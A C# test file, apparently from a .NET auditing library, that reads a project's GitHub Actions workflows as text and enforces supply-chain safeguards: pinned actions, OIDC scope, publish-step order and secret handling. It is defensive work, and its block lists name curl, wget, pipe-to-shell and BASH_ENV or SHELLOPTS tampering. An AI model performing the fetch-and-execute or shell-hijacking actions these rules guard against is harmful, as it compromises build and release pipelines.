using System.Text.RegularExpressions;

namespace EccentricWare.Web3.Auditing.Tests;

/// <summary>
/// Text checks of the two GitHub workflows, because a mistake in them is a release-critical mistake that no other test sees: an action
/// that is not pinned, the OIDC permission on the wrong job, a publish that a manual run can reach, attacker-influenced text in a script, a push before the
/// login, a second secret. They read <c>.github/workflows</c> as lines and indentation, because the workflows are plain block YAML and
/// no YAML library may be added without the maintainer's approval. Each rule is a function over the text, so
/// <see cref="TheRule_FailsWhenItsMutationIsApplied"/> can apply the matching mutation to the real text and prove that the rule fails.
/// The two scripts that decide what is published (the version step and the release-commit guard) are also run with bash: see
/// WorkflowTests.Scripts.cs. Workflows only run on GitHub: these tests cannot show that a run succeeds.
/// </summary>
[TestClass]
public sealed partial class WorkflowTests
{
    private static readonly string Workflows = Path.Combine(BuildInputPaths.Root, ".github", "workflows");

    private const string GuardStepName = "- name: Check the release commit is on main";

    // ---- The rules. Each returns what is wrong, so an empty list is a pass. ----

    // Every uses: line names an action by a 40-hex commit, followed by a version comment ("# v1.2.3").
    private static List<string> UnpinnedActions(string text) =>
        [.. Lines(text).Where(IsCode).Where(l => UsesKey().IsMatch(l) && !PinnedUses().IsMatch(l)).Select(l => "not pinned: " + l.Trim())];

    // The workflow-level permissions are exactly contents: read, no permission is write except id-token, and id-token: write exists
    // exactly once, inside the publish job (idTokenAllowed), or nowhere (not allowed). Trailing comments and quotes are dropped first,
    // so that neither hides a grant.
    private static List<string> PermissionProblems(string text, bool idTokenAllowed)
    {
        List<string> problems = [];
        string[] lines = Lines(text);
        if (!TopBlock(lines, "permissions:").SequenceEqual(["  contents: read"]))
        {
            problems.Add("the workflow-level permissions are not exactly contents: read");
        }

        foreach (string line in lines.Where(IsCode).Where(l => WriteGrant().IsMatch(Plain(l)) && Plain(l).Trim() != "id-token: write"))
        {
            problems.Add("a write permission other than id-token: " + line.Trim());
        }

        int[] writes = [.. Enumerable.Range(0, lines.Length).Where(i => IsCode(lines[i]) && Plain(lines[i]).Trim() == "id-token: write")];
        if (!idTokenAllowed)
        {
            problems.AddRange(writes.Select(_ => "id-token: write in a workflow that must not have it"));
        }
        else if (writes.Length != 1)
        {
            problems.Add($"id-token: write appears {writes.Length} times, expected exactly once");
        }
        else
        {
            (int start, int end) = JobRange(lines, "publish");
            if (writes[0] < start || writes[0] >= end)
            {
                problems.Add("id-token: write is outside the publish job");
            }
        }

        return problems;
    }

    private const string PublishCondition = "    if: github.event_name == 'release' && needs.gates.outputs.version != ''";

    // The six steps of the publish job, exactly: every code line, with the pinned action commits shown as <pin> (the pin form is checked by
    // EveryAction_IsPinnedToACommit_WithAVersionComment) and the indentation of a step's "- " removed. The publish job holds the OIDC
    // permission and receives the temporary API key, so a change to what any of these steps runs (a push's --source, --no-symbols,
    // --api-key, a login input, the download path, the record checks) must be made here on purpose, in the same change, and reviewed.
    // Adding a step or an action (for example setup-dotnet, the fix if the first publish cannot find a dotnet CLI) changes this array
    // (which fixes the step count), the allow-list of actions in PublishJobProblems and its forbidden list (actions/setup-dotnet).
    private static readonly string[] PublishSteps =
    [
            """
            - uses: actions/download-artifact@<pin>
              with:
                name: packages
                path: packages
            """,
            """
            - name: Verify the package record (no secret in this step)
              env:
                RECORD_SHA256: ${{ needs.gates.outputs.package-record-sha256 }}
                VERSION: ${{ needs.gates.outputs.version }}
              run: |
                cd packages
                [[ -n "$RECORD_SHA256" && -n "$VERSION" ]]
                expected="$(printf '%s\n' "EccentricWare.Web3.Auditing.$VERSION.nupkg" "EccentricWare.Web3.Auditing.$VERSION.snupkg" package-hashes.sha256 | LC_ALL=C sort)"
                [[ "$(find . -mindepth 1 -printf '%f\n' | LC_ALL=C sort)" == "$expected" ]]
                echo "$RECORD_SHA256  package-hashes.sha256" | sha256sum --check --strict
                sha256sum --check --strict package-hashes.sha256
                [[ "$(wc -l < package-hashes.sha256)" == 2 ]]
            """,
            """
            - name: Show the dotnet CLI
              run: dotnet --version
            """,
            """
            - name: NuGet login (OIDC to a temporary API key)
              id: login
              uses: NuGet/login@<pin>
              with:
                user: ${{ secrets.NUGET_USER }}
            """,
            """
            - name: Push the package
              env:
                NUGET_API_KEY: ${{ steps.login.outputs.NUGET_API_KEY }}
                VERSION: ${{ needs.gates.outputs.version }}
              run: >
                dotnet nuget push "packages/EccentricWare.Web3.Auditing.$VERSION.nupkg" --no-symbols
                --api-key "$NUGET_API_KEY" --source https://api.nuget.org/v3/index.json
            """,
            """
            - name: Push the symbols
              env:
                NUGET_API_KEY: ${{ steps.login.outputs.NUGET_API_KEY }}
                VERSION: ${{ needs.gates.outputs.version }}
              run: >
                dotnet nuget push "packages/EccentricWare.Web3.Auditing.$VERSION.snupkg"
                --api-key "$NUGET_API_KEY" --source https://api.nuget.org/v3/index.json
            """,
    ];

    // The keys of the publish job itself, in order. Any other (env, defaults, container, services, strategy) would change what runs beside
    // the OIDC permission without changing a step.
    private static readonly string[] PublishKeys = ["name", "needs", "if", "runs-on", "timeout-minutes", "environment", "permissions", "concurrency", "steps"];

    // The publish job needs the gates, runs only for a release event whose gates produced a version (the exact condition), uses the
    // production environment, serialises publishes in the group nuget-publish, runs exactly the listed steps (every line of each: see
    // PublishSteps) and the two allowed actions, and never checks out, restores, builds, packs, downloads code or runs package code.
    private static List<string> PublishJobProblems(string text)
    {
        List<string> problems = [];
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "publish");
        string[] job = [.. lines[start..end].Where(IsCode)];
        string[] keys = [.. job.Where(l => Indent(l) == 4).Select(l => l.Trim().Split(':')[0])];
        if (!keys.SequenceEqual(PublishKeys))
        {
            problems.Add($"the publish job's keys are [{string.Join(", ", keys)}], expected [{string.Join(", ", PublishKeys)}]");
        }

        if (!job.Contains("    environment: production"))
        {
            problems.Add("the publish job has no environment: production");
        }

        if (!job.Contains("    needs: gates"))
        {
            problems.Add("the publish job does not need: gates");
        }

        if (job.Count(l => l.StartsWith("    if:", StringComparison.Ordinal)) != 1 || !job.Contains(PublishCondition))
        {
            problems.Add($"the publish job's if: is not exactly '{PublishCondition.Trim()}'");
        }

        if (!job.Contains("    concurrency:") || !job.Contains("      cancel-in-progress: false"))
        {
            problems.Add("the publish job has no concurrency group with cancel-in-progress: false");
        }

        string[] uses = [.. job.Where(l => UsesKey().IsMatch(l)).Select(l => UsesKey().Replace(l, string.Empty).Trim().Split('@')[0])];
        if (!uses.SequenceEqual(["actions/download-artifact", "NuGet/login"]))
        {
            problems.Add($"the publish job's actions are [{string.Join(", ", uses)}], expected only actions/download-artifact and NuGet/login");
        }

        string[] actual = [.. Steps(lines, (start, end)).Select(s => string.Join('\n', s.Text.Split('\n').Select(l => PinComment().Replace(l.Length >= 6 ? l[6..] : l, "@<pin>"))))];
        if (actual.Length != PublishSteps.Length)
        {
            problems.Add($"the publish job has {actual.Length} steps, expected {PublishSteps.Length}");
        }

        for (int i = 0; i < Math.Min(actual.Length, PublishSteps.Length); i++)
        {
            if (actual[i] != PublishSteps[i])
            {
                problems.Add($"publish step {i + 1} is not exactly the expected text; found:\n{actual[i]}");
            }
        }

        if (!job.Contains("      group: nuget-publish"))
        {
            problems.Add("the publish job's concurrency group is not exactly nuget-publish");
        }

        foreach (string forbidden in new[] { "actions/checkout", "actions/setup-dotnet", "dotnet restore", "dotnet build", "dotnet pack", "dotnet test", "dotnet publish", "dotnet msbuild", "scripts/", "curl", "wget" })
        {
            if (job.Any(l => l.Contains(forbidden, StringComparison.Ordinal)))
            {
                problems.Add("the publish job must not use " + forbidden);
            }
        }

        if (job.Any(l => PipeToShell().IsMatch(l)))
        {
            problems.Add("the publish job must not pipe into a shell or use eval");
        }

        return problems;
    }

    // The gates job runs repository code (tests, analysers, MSBuild), so no line of it may grant a permission, name an environment or
    // mention an OIDC token, in any spelling, quoting or flow style. The scan is of every code line of the job (comments excluded, because
    // the guard step's comment must be able to say "environment"), case-insensitive.
    private static List<string> GatesJobProblems(string text)
    {
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "gates");
        return
        [
            .. lines[start..end]
                .Where(IsCode)
                .Where(l => new[] { "id-token", "permissions", "environment" }.Any(token => l.Contains(token, StringComparison.OrdinalIgnoreCase)))
                .Select(l => "the gates job mentions id-token, permissions or environment: " + l.Trim()),
        ];
    }

    // NUGET_API_KEY (the login step's key) is read only by the two push steps: as their own env entry and in their own script. It is never
    // set at job level, in the gates job or in any other step.
    private static List<string> ApiKeyProblems(string text)
    {
        string[] lines = Lines(text);
        List<Step> pushes = [.. Steps(lines, JobRange(lines, "publish")).Where(s => s.Text.Contains("dotnet nuget push", StringComparison.Ordinal))];
        List<string> problems = [];
        if (pushes.Count != 2)
        {
            problems.Add($"the publish job has {pushes.Count} push steps, expected 2");
        }

        for (int i = 0; i < lines.Length; i++)
        {
            if (IsCode(lines[i]) && lines[i].Contains("NUGET_API_KEY", StringComparison.Ordinal) && !pushes.Any(p => i >= p.Start && i < p.End))
            {
                problems.Add("NUGET_API_KEY outside a push step: " + lines[i].Trim());
            }
        }

        foreach (Step push in pushes.Where(p => !p.Text.Split('\n').Contains("          NUGET_API_KEY: ${{ steps.login.outputs.NUGET_API_KEY }}")))
        {
            problems.Add("a push step does not take NUGET_API_KEY from the login step's output through its own env");
        }

        return problems;
    }

    // No run: script contains an expression. Anything an attacker can influence (a tag name, a branch name, a title) reaches a script
    // only through env:, quoted. Shell comments count: GitHub substitutes expressions before the shell sees the script.
    private static List<string> InjectionProblems(string text) =>
        [.. RunBlocks(Lines(text)).Where(b => b.Contains("${{", StringComparison.Ordinal)).Select(b => "an expression inside a run block: " + b.Trim())];

    // Hash record checked (the record against the gates job's output, then the files against the record), then login, then every push.
    private static List<string> OrderProblems(string text)
    {
        string[] lines = Lines(text);
        List<Step> steps = Steps(lines, JobRange(lines, "publish"));
        string[] recordChecks =
        [
            "RECORD_SHA256: ${{ needs.gates.outputs.package-record-sha256 }}",
            "echo \"$RECORD_SHA256  package-hashes.sha256\" | sha256sum --check --strict",
            "sha256sum --check --strict package-hashes.sha256",
        ];
        int verify = steps.FindIndex(s => recordChecks.All(check => s.Text.Split('\n').Any(l => l.Trim() == check)));
        int login = steps.FindIndex(s => s.Text.Contains("NuGet/login@", StringComparison.Ordinal));
        int[] pushes = [.. Enumerable.Range(0, steps.Count).Where(i => steps[i].Text.Contains("dotnet nuget push", StringComparison.Ordinal))];
        List<string> problems = [];
        if (verify < 0 || login < 0 || pushes.Length == 0)
        {
            problems.Add("the publish job lacks a step with the exact record-hash comparison and file check, the login or a push");
        }
        else
        {
            if (verify > login)
            {
                problems.Add("the record check comes after the login");
            }

            if (pushes.Any(p => p < login))
            {
                problems.Add("a push comes before the login");
            }
        }

        return problems;
    }

    // The only secret is NUGET_USER, and only the release workflow may read it.
    private static List<string> SecretProblems(string text, bool nugetUserAllowed) =>
        [.. Lines(text).Where(IsCode).Where(l => (nugetUserAllowed ? OtherSecret() : AnySecret()).IsMatch(l)).Select(l => "uses a secret: " + l.Trim())];

    // Every job runs on ubuntu-24.04: the tests are verified on Linux x64 only (roadmap R-21).
    private static List<string> RunnerProblems(string text)
    {
        string[] runsOn = [.. Lines(text).Where(IsCode).Where(l => l.TrimStart().StartsWith("runs-on:", StringComparison.Ordinal)).Select(l => l.Trim())];
        return runsOn.Length == 0 ? ["no runs-on"] : [.. runsOn.Where(r => r != "runs-on: ubuntu-24.04").Select(r => "not ubuntu-24.04: " + r)];
    }

    // The inputs of every checkout step, per workflow. persist-credentials: false drops the token from the local git configuration.
    private static readonly string[] CiCheckoutInputs = ["persist-credentials: false"];

    private static readonly string[] ReleaseCheckoutInputs = ["fetch-depth: 0", "persist-credentials: false"];

    // Every checkout step is exactly the pinned action with these inputs: another input (ref, repository, path) could build and publish
    // something other than the commit that started the run.
    private static List<string> CheckoutProblems(string text, string[] inputs)
    {
        string[] lines = Lines(text);
        string expected = string.Join('\n', ["      - uses: actions/checkout@<pin>", "        with:", .. inputs.Select(i => "          " + i)]);
        return
        [
            .. JobNames(lines)
                .SelectMany(job => Steps(lines, JobRange(lines, job))
                    .Where(s => s.Text.Contains("actions/checkout@", StringComparison.Ordinal))
                    .Where(s => string.Join('\n', s.Text.Split('\n').Select(l => PinComment().Replace(l, "@<pin>"))) != expected)
                    .Select(s => $"a checkout in {job} is not exactly the expected step; found:\n{s.Text}")),
        ];
    }

    // ci.yml: every push to main, every pull request and a manual run. release.yml: a published release and a manual run. The whole on:
    // block is compared, so that no filter can switch a run off and no other trigger, a tag among them, can appear.
    private static readonly string[] CiTriggers = ["  push:", "    branches: [main]", "  pull_request:", "  workflow_dispatch:"];

    private static readonly string[] ReleaseTriggers = ["  release:", "    types: [published]", "  workflow_dispatch:"];

    private static List<string> TriggerProblems(string text, string[] expected)
    {
        string[] block = TopBlock(Lines(text), "on:");
        return block.SequenceEqual(expected) ? [] : [$"the on: block is [{string.Join(" | ", block)}], expected [{string.Join(" | ", expected)}]"];
    }

    // The only conditions in each workflow, in order. A condition anywhere else would switch a job or a step off while the rules that
    // look for its lines still found them.
    private static readonly string[] CiConditions = ["        if: always()", "        if: always()"];

    private static readonly string[] ReleaseConditions = ["        if: github.event_name == 'release'", PublishCondition];

    private static List<string> ConditionProblems(string text, string[] expected)
    {
        string[] actual = [.. Lines(text).Where(IsCode).Where(l => ConditionKey().IsMatch(l))];
        return actual.SequenceEqual(expected) ? [] : [$"the conditions are [{string.Join(" | ", actual.Select(l => l.Trim()))}], expected [{string.Join(" | ", expected.Select(l => l.Trim()))}]"];
    }

    // Every env of each workflow outside the publish job, in order: the job and step that hold it, its key line and every line under it.
    private static readonly string[] CiEnvironments =
    [
        "env: | DOTNET_NOLOGO: \"true\" | DOTNET_CLI_TELEMETRY_OPTOUT: \"true\"",
        "build-test-pack | - name: Test with invariant globalization | env: | DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"",
        "postgres-heavy | - name: Test the large PostgreSQL tier | env: | AUDITING_PG_HEAVY: \"1\"",
    ];

    private static readonly string[] ReleaseEnvironments =
    [
        "env: | DOTNET_NOLOGO: \"true\" | DOTNET_CLI_TELEMETRY_OPTOUT: \"true\"",
        "gates | - name: Resolve version (the tag must equal the Version in Directory.Build.props) | env: | TAG_NAME: ${{ github.event.release.tag_name }}",
        "gates | - name: Test with invariant globalization | env: | DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"",
        "gates | - name: Check the package | env: | PACKAGE_VERSION: ${{ steps.version.outputs.package-version }}",
    ];

    // A variable can hollow a gate whose steps and scripts are unchanged: VSTestListTests=true lists the tests and runs none, and
    // DOTNET_CLI_UI_LANGUAGE translates the line the vulnerability check looks for. So any env entry of the workflow, a job or a step that
    // is added, changed, removed or moved fails. The publish job is left out: PublishJobProblems holds its keys and steps whole.
    private static List<string> EnvironmentProblems(string text, string[] expected)
    {
        string[] lines = Lines(text);
        string[] jobs = [.. JobNames(lines)];
        List<string> actual = [];
        for (int i = 0; i < lines.Length; i++)
        {
            Match key = EnvKey().Match(lines[i]);
            if (!IsCode(lines[i]) || !key.Success)
            {
                continue;
            }

            string? job = jobs.SingleOrDefault(name => JobRange(lines, name) is var (start, end) && i >= start && i < end);
            if (job == "publish")
            {
                continue;
            }

            string? step = job is null ? null : Steps(lines, JobRange(lines, job)).SingleOrDefault(s => i >= s.Start && i < s.End)?.Text.Split('\n')[0].Trim();
            IEnumerable<string> under = lines.Skip(i + 1).TakeWhile(l => !IsCode(l) || Indent(l) > key.Groups["column"].Length).Where(IsCode);
            actual.Add(string.Join(" | ", new[] { job, step, lines[i].Trim() }.Concat(under.Select(l => l.Trim())).OfType<string>()));
        }

        return actual.SequenceEqual(expected) ? [] : [$"the env entries are not the expected ones; found:\n{string.Join('\n', actual)}"];
    }

    // Each workflow sets bash once for every step, which GitHub then runs with -eo pipefail: without it a failing command on the left
    // of a pipe passes. No job or step chooses another shell or other defaults. The workflow env, which every job inherits (the publish
    // job among them), is exactly the two dotnet switches. A job's or a step's own env is compared by EnvironmentProblems, and
    // neither workflow may name BASH_ENV (a file bash runs before each script) or SHELLOPTS (options bash starts with, noexec among them).
    private static List<string> ShellAndEnvironmentProblems(string text)
    {
        string[] lines = Lines(text);
        List<string> problems = [];
        if (!TopBlock(lines, "defaults:").SequenceEqual(["  run:", "    shell: bash"]) || lines.Where(IsCode).Count(l => DefaultsOrShellKey().IsMatch(l)) != 2)
        {
            problems.Add("the shell is not set exactly once, as the workflow default shell: bash");
        }

        if (!TopBlock(lines, "env:").SequenceEqual(["  DOTNET_NOLOGO: \"true\"", "  DOTNET_CLI_TELEMETRY_OPTOUT: \"true\""]))
        {
            problems.Add("the workflow env is not exactly DOTNET_NOLOGO and DOTNET_CLI_TELEMETRY_OPTOUT");
        }

        problems.AddRange(lines.Where(IsCode)
            .Where(l => l.Contains("BASH_ENV", StringComparison.Ordinal) || l.Contains("SHELLOPTS", StringComparison.Ordinal))
            .Select(l => "a variable that changes how bash runs a script: " + l.Trim()));

        return problems;
    }

    // The version is the props Version: the gates read it with msbuild, and no pack or build command sets a version property.
    private static List<string> VersionProblems(string text)
    {
        string[] code = [.. Lines(text).Where(IsCode)];
        List<string> problems = [.. code.Where(l => VersionOverride().IsMatch(l)).Select(l => "a version override: " + l.Trim())];
        if (!code.Any(l => l.Contains("-getProperty:Version", StringComparison.Ordinal)))
        {
            problems.Add("the gates do not read the Version from the props file");
        }

        return problems;
    }

    // The code lines the gates job of release.yml must hold, in this order (not necessarily adjacent): the SDK band, the version step, then
    // restore, build, both test runs (the second under invariant globalization), the vulnerable-package check, pack, the package check,
    // the record and the upload. Lines are trimmed, with the pinned action commits shown as <pin>.
    private static readonly string[] GatesPipeline =
    [
        "- uses: actions/checkout@<pin>",
        "- name: Check the release commit is on main",
        "- name: Use a private .NET install folder",
        "- uses: actions/setup-dotnet@<pin>",
        "dotnet-version: 10.0.1xx",
        "[[ \"$sdk\" == 10.0.1* ]]",
        "[[ \"$(command -v dotnet)\" == \"$DOTNET_INSTALL_DIR/dotnet\" ]]",
        "[[ \"$DOTNET_ROOT\" == \"$DOTNET_INSTALL_DIR\" ]]",
        "id: version",
        "run: dotnet restore EccentricWare.Web3.Auditing.slnx",
        "run: dotnet build EccentricWare.Web3.Auditing.slnx -c Release --no-restore",
        "- name: Test",
        "run: dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 10m",
        "- name: Test with invariant globalization",
        "DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"",
        "run: dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 10m",
        "dotnet list EccentricWare.Web3.Auditing.slnx package --vulnerable --include-transitive | tee \"$RUNNER_TEMP/vulnerable.log\"",
        "if grep -q \"has the following vulnerable packages\" \"$RUNNER_TEMP/vulnerable.log\"; then",
        "exit 1",
        "- name: Pack",
        "run: dotnet pack src/EccentricWare.Web3.Auditing -c Release --no-build -o artifacts/packages /p:RepositoryCommit=\"$GITHUB_SHA\"",
        "- name: Check the package",
        "PACKAGE_VERSION: ${{ steps.version.outputs.package-version }}",
        "run: bash scripts/check-package.sh artifacts/packages \"$PACKAGE_VERSION\"",
        "id: record",
        "- uses: actions/upload-artifact@<pin>",
    ];

    // The same for ci.yml: the SDK band, restore, build, both test runs, the vulnerable-package check, pack and the package check, then the upload.
    private static readonly string[] CiPipeline =
    [
        "- uses: actions/checkout@<pin>",
        "- name: Use a private .NET install folder",
        "- uses: actions/setup-dotnet@<pin>",
        "dotnet-version: 10.0.1xx",
        "[[ \"$sdk\" == 10.0.1* ]]",
        "[[ \"$(command -v dotnet)\" == \"$DOTNET_INSTALL_DIR/dotnet\" ]]",
        "[[ \"$DOTNET_ROOT\" == \"$DOTNET_INSTALL_DIR\" ]]",
        "run: dotnet restore EccentricWare.Web3.Auditing.slnx",
        "run: dotnet build EccentricWare.Web3.Auditing.slnx -c Release --no-restore",
        "- name: Test",
        "dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 10m",
        "--logger \"trx;LogFileName=test-results.trx\" --results-directory TestResults",
        "- name: Test with invariant globalization",
        "DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"",
        "dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 10m",
        "--logger \"trx;LogFileName=test-results-invariant.trx\" --results-directory TestResults",
        "dotnet list EccentricWare.Web3.Auditing.slnx package --vulnerable --include-transitive | tee \"$RUNNER_TEMP/vulnerable.log\"",
        "if grep -q \"has the following vulnerable packages\" \"$RUNNER_TEMP/vulnerable.log\"; then",
        "exit 1",
        "- name: Pack and check the package",
        "dotnet pack src/EccentricWare.Web3.Auditing -c Release --no-build -o \"$RUNNER_TEMP/packages\" /p:RepositoryCommit=\"$GITHUB_SHA\"",
        "version=\"$(dotnet msbuild src/EccentricWare.Web3.Auditing -getProperty:Version)\"",
        "bash scripts/check-package.sh \"$RUNNER_TEMP/packages\" \"$version\"",
        "- name: Upload test results",
        "uses: actions/upload-artifact@<pin>",
    ];

    // The job holds every line of `expected` in order, and no line of the workflow says continue-on-error: a step that is removed,
    // reordered or made non-fatal must fail here, not run silently on GitHub. What each script does is held by ScriptProblems, and a
    // step switched off by a condition fails ConditionProblems.
    private static List<string> PipelineProblems(string text, string job, string[] expected) =>
        [.. OrderedProblems(Lines(text), job, expected), .. SwallowedFailures(text)];

    // Every run: script of a workflow, in order and in full. Looking for expected lines is not enough: an added exit 0, `|| :` or
    // set +o errexit, a log emptied before it is read, or a comment in a folded block leaves every one of them in place.
    private static List<string> ScriptProblems(string text, string[] expected)
    {
        List<string> actual = Scripts(text);
        for (int i = 0; i < Math.Max(actual.Count, expected.Length); i++)
        {
            if (i >= actual.Count || i >= expected.Length || actual[i] != expected[i])
            {
                return [$"run script {i + 1} of {actual.Count} is not the expected one of {expected.Length}; found:\n{(i < actual.Count ? actual[i] : "none")}"];
            }
        }

        return [];
    }

    // The job holds every line of `expected` in order.
    private static List<string> OrderedProblems(string[] lines, string job, string[] expected)
    {
        (int start, int end) = JobRange(lines, job);
        string[] code = [.. lines[start..end].Where(IsCode).Select(l => PinComment().Replace(l.Trim(), "@<pin>"))];
        List<string> problems = [];
        int at = 0;
        foreach (string line in expected)
        {
            int found = Array.IndexOf(code, line, at);
            if (found < 0)
            {
                problems.Add($"{job}: '{line}' is missing or out of order (after line {at} of the job's code)");
                break;
            }

            at = found + 1;
        }

        return problems;
    }

    // No step or job of the workflow may fail without failing the run.
    private static IEnumerable<string> SwallowedFailures(string text) =>
        Lines(text).Where(IsCode)
            .Where(l => l.Contains("continue-on-error", StringComparison.Ordinal))
            .Select(l => "a line that lets a failure pass: " + l.Trim());

    // The second job of ci.yml, the large PostgreSQL tests: the same SDK band, restore and build, then one test run of its own that
    // switches the tier on and selects it.
    private static readonly string[] HeavyPipeline =
    [
        "timeout-minutes: 20",
        "- uses: actions/checkout@<pin>",
        "- name: Use a private .NET install folder",
        "- uses: actions/setup-dotnet@<pin>",
        "dotnet-version: 10.0.1xx",
        "[[ \"$sdk\" == 10.0.1* ]]",
        "[[ \"$(command -v dotnet)\" == \"$DOTNET_INSTALL_DIR/dotnet\" ]]",
        "[[ \"$DOTNET_ROOT\" == \"$DOTNET_INSTALL_DIR\" ]]",
        "run: dotnet restore EccentricWare.Web3.Auditing.slnx",
        "run: dotnet build EccentricWare.Web3.Auditing.slnx -c Release --no-restore",
        "- name: Test the large PostgreSQL tier",
        "AUDITING_PG_HEAVY: \"1\"",
        "dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 17m",
        "--filter \"TestCategory=PostgresHeavy\"",
        "--logger \"trx;LogFileName=test-results-postgres-heavy.trx\" --results-directory TestResults",
    ];

    // ci.yml has exactly its two jobs. The large tier is switched on in the second only, that job cannot be skipped by a condition
    // (the upload keeps its always()) or wait for another, and it asks for no permission or environment of its own.
    private static List<string> HeavyJobProblems(string text)
    {
        string[] lines = Lines(text);
        string[] jobs = [.. JobNames(lines)];
        if (!jobs.SequenceEqual(["build-test-pack", "postgres-heavy"]))
        {
            return [$"the jobs of ci.yml are [{string.Join(", ", jobs)}], expected [build-test-pack, postgres-heavy]"];
        }

        (int start, int end) = JobRange(lines, "postgres-heavy");
        List<string> problems = OrderedProblems(lines, "postgres-heavy", HeavyPipeline);
        problems.AddRange(SwallowedFailures(text));
        int switches = lines.Count(l => IsCode(l) && l.Contains("AUDITING_PG_HEAVY", StringComparison.Ordinal));
        if (switches != 1)
        {
            problems.Add($"AUDITING_PG_HEAVY appears {switches} times, expected once, in the postgres-heavy job");
        }

        problems.AddRange(lines[start..end]
            .Where(IsCode)
            .Where(l => new[] { "if:", "needs:", "permissions", "environment" }.Any(token => l.Trim().StartsWith(token, StringComparison.Ordinal)) && l.Trim() != "if: always()")
            .Select(l => "the postgres-heavy job must not set " + l.Trim()));
        return problems;
    }

    private static List<string> GatesPipelineProblems(string text) => PipelineProblems(text, "gates", GatesPipeline);

    private static List<string> CiPipelineProblems(string text) => PipelineProblems(text, "build-test-pack", CiPipeline);

    // The gates job checks, right after the checkout and only for a release event, that the checked-out commit is the release commit
    // (the tag was not moved since the event) and that it is on main, with the history that needs.
    private static List<string> MainGuardProblems(string text)
    {
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "gates");
        List<Step> steps = Steps(lines, (start, end));
        List<string> problems = [];
        if (!lines[start..end].Where(IsCode).Contains("          fetch-depth: 0"))
        {
            problems.Add("the checkout does not fetch the history");
        }

        int guard = steps.FindIndex(s => s.Text.Contains(GuardStepName, StringComparison.Ordinal));
        if (guard < 0)
        {
            problems.Add("no step named: " + GuardStepName);
            return problems;
        }

        string[] code = steps[guard].Text.Split('\n');
        if (guard != 1 || !steps[0].Text.Contains("actions/checkout@", StringComparison.Ordinal))
        {
            problems.Add("the guard is not the step right after the checkout");
        }

        if (!code.Contains("        if: github.event_name == 'release'"))
        {
            problems.Add("the guard step's if: is not exactly: if: github.event_name == 'release'");
        }

        int head = Array.FindIndex(code, l => l.Trim() == "if [[ \"$(git rev-parse HEAD)\" != \"$GITHUB_SHA\" ]]; then");
        int ancestor = Array.FindIndex(code, l => l.Trim() == "if ! git merge-base --is-ancestor \"$GITHUB_SHA\" origin/main; then");
        if (head < 0)
        {
            problems.Add("no check that the checked-out commit is the release commit");
        }

        if (ancestor < 0)
        {
            problems.Add("no check that the release commit is an ancestor of origin/main");
        }

        if (head > ancestor && ancestor >= 0)
        {
            problems.Add("the ancestor check comes before the check that HEAD is the release commit");
        }

        return problems;
    }

    // The gates job passes the release version and the hash of the package record on as job outputs, records the hash of both packages, and uploads the packages and the record.
    private static List<string> GatesRecordProblems(string text)
    {
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "gates");
        List<Step> steps = Steps(lines, (start, end));
        List<string> problems = [];
        int record = steps.FindIndex(s => s.Text.Split('\n').Any(l => l.Trim() == "id: record"));
        int upload = steps.FindIndex(s => s.Text.Contains("actions/upload-artifact@", StringComparison.Ordinal) && s.Text.Split('\n').Any(l => l.Trim() == "name: packages"));
        if (record < 0 || upload < 0 || record > upload)
        {
            problems.Add("the gates job has no record step with id: record before an upload of the artefact named packages");
            return problems;
        }

        string[] recordCode = [.. steps[record].Text.Split('\n').Select(l => l.Trim())];
        foreach (string required in new[]
        {
            "cd artifacts/packages",
            "sha256sum -- *.nupkg *.snupkg > package-hashes.sha256",
            "echo \"sha256=$(sha256sum package-hashes.sha256 | cut -d' ' -f1)\" >> \"$GITHUB_OUTPUT\"",
        })
        {
            if (!recordCode.Contains(required))
            {
                problems.Add("the record step lacks: " + required);
            }
        }

        if (!lines[start..end].Where(IsCode).Contains("      package-record-sha256: ${{ steps.record.outputs.sha256 }}"))
        {
            problems.Add("the job output package-record-sha256 is not the record step's sha256 output");
        }

        if (!lines[start..end].Where(IsCode).Contains("      version: ${{ steps.version.outputs.release-version }}"))
        {
            problems.Add("the job output version is not the version step's release-version output");
        }

        string[] uploadCode = steps[upload].Text.Split('\n');
        int path = Array.FindIndex(uploadCode, l => l.Trim() == "path: |");
        string[] globs = path < 0 ? [] : [.. uploadCode.Skip(path + 1).TakeWhile(l => Indent(l) > Indent(uploadCode[path])).Select(l => l.Trim())];
        if (!globs.SequenceEqual(["artifacts/packages/*.nupkg", "artifacts/packages/*.snupkg", "artifacts/packages/package-hashes.sha256"]))
        {
            problems.Add($"the upload paths are [{string.Join(", ", globs)}], expected the .nupkg, the .snupkg and package-hashes.sha256");
        }

        if (!uploadCode.Select(l => l.Trim()).Contains("if-no-files-found: error"))
        {
            problems.Add("the upload does not fail when a file is missing");
        }

        return problems;
    }

    // ---- The tests on the real files. ----

    [TestMethod]
    public void TheWorkflowFolder_HasCiYmlAndReleaseYml_AndOnlyReleaseYmlCanPublish()
    {
        // nuget.org's Trusted Publishing policy names the file release.yml, so the name is part of the contract.
        Assert.IsTrue(File.Exists(Path.Combine(Workflows, "ci.yml")), "ci.yml is missing");
        Assert.IsTrue(File.Exists(Path.Combine(Workflows, "release.yml")), "release.yml is missing");
        foreach (string file in Directory.EnumerateFiles(Workflows).Where(f => Path.GetFileName(f) != "release.yml"))
        {
            string text = File.ReadAllText(file);
            string name = Path.GetFileName(file);
            Assert.DoesNotContain("id-token", text, $"{name} asks for an OIDC token");
            Assert.DoesNotContain("NuGet/login", text, $"{name} logs in to NuGet");
            Assert.DoesNotContain("nuget push", text, StringComparison.OrdinalIgnoreCase, $"{name} publishes");
        }
    }

    [TestMethod]
    public void EveryAction_IsPinnedToACommit_WithAVersionComment()
    {
        int total = 0;
        foreach (string name in new[] { "ci.yml", "release.yml" })
        {
            string text = Read(name);
            Assert.IsEmpty(UnpinnedActions(text), name);
